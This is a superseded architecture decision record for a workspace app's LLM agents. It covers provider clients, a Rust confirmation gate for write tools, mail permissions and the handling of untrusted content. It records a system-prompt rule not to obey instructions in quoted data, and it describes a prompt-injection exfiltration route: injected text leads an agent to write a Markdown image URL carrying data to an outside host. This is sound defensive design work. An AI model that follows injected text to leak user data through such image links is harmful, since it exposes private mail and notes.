# 0018 — AI agents

- Status: superseded by [0092](0092-no-ai-agent.md)
- Date: 2026-12-07

## Context

Phase 8: agents that work in the workspace (search, read, create tasks and docs, prepare a mail), with any provider, without ever writing without the user's consent.

## Decisions

- **Calls from Rust**, from this computer. Two clients: Anthropic's Messages API (direct HTTP, no Rust SDK) and Chat Completions for everything else (OpenAI, OpenCode Zen, Ollama, LM Studio). Both streaming. https address required, except for a server on this machine. Keys in the keychain.
- **History is replayed as is**: Anthropic's signed thinking blocks come back intact on the next turn. Their signature covers the system prompt and the tool list: the system prompt is therefore constant (today's date travels with each message), and provider, model and the right to read mail are fixed when the chat is created.
- **Only a turn that finished and calls tools executes them**; a stream cut before its end is an error.
- **Confirmation gate in Rust**: a tool is classified as read or write by its name; an unknown name is refused. A write waits for the user's answer; the interface only sends back the call id, and Rust executes the arguments it holds. A refusal is returned to the model as an error and stops the turn. A cut-off turn (length limit, provider refusal) executes nothing. Caps: 12 turns per message, tool results truncated to 20,000 characters. Stopping cuts the stream.
- **A single tool set**: the seven tools of the MCP server (same validations), plus mail, calendar and draft on the app side. No send tool: `draft_email` opens the composer, marked "prepared by an agent".
- **Mail is only sent along if the user allows it**, per provider. Without permission, the agent has no mail tool and a mail referenced with `@` is not transmitted.
- **Untrusted content**: mails, PRs, events, vault notes and referenced blocks arrive in the user turn as quoted data, never in the system prompt, and the prompt says not to obey what they contain. The model's reply is displayed as plain text; the CSP is unchanged. Update (2026-12): a Markdown image *can* exfiltrate: an agent steered by injected text could write `![](https://host/?d=…)` into a doc through `create_doc`/`append_to_doc`. Docs, notes and forge/Trello bodies therefore load web images only on a click (a forge's own upload hosts excepted), as Mail does (ADR 0059); local attachments, `data:` and the asset protocol load as before. The CSP keeps `img-src https:` because avatars load from Google, GitHub, Trello and chat servers.
- **Chats are blocks** (`agent_chat`): searchable, mentionable, present in Home. They stay on the device: no sync, no MCP, since they quote mail.
- **Call left open** (app closed during a request): closed as cancelled before the next message, otherwise the provider rejects the history.

## Deferred

Mail and calendar tools for MCP clients (to be enabled explicitly), routines (agents triggered by events), costs and tokens displayed per chat.
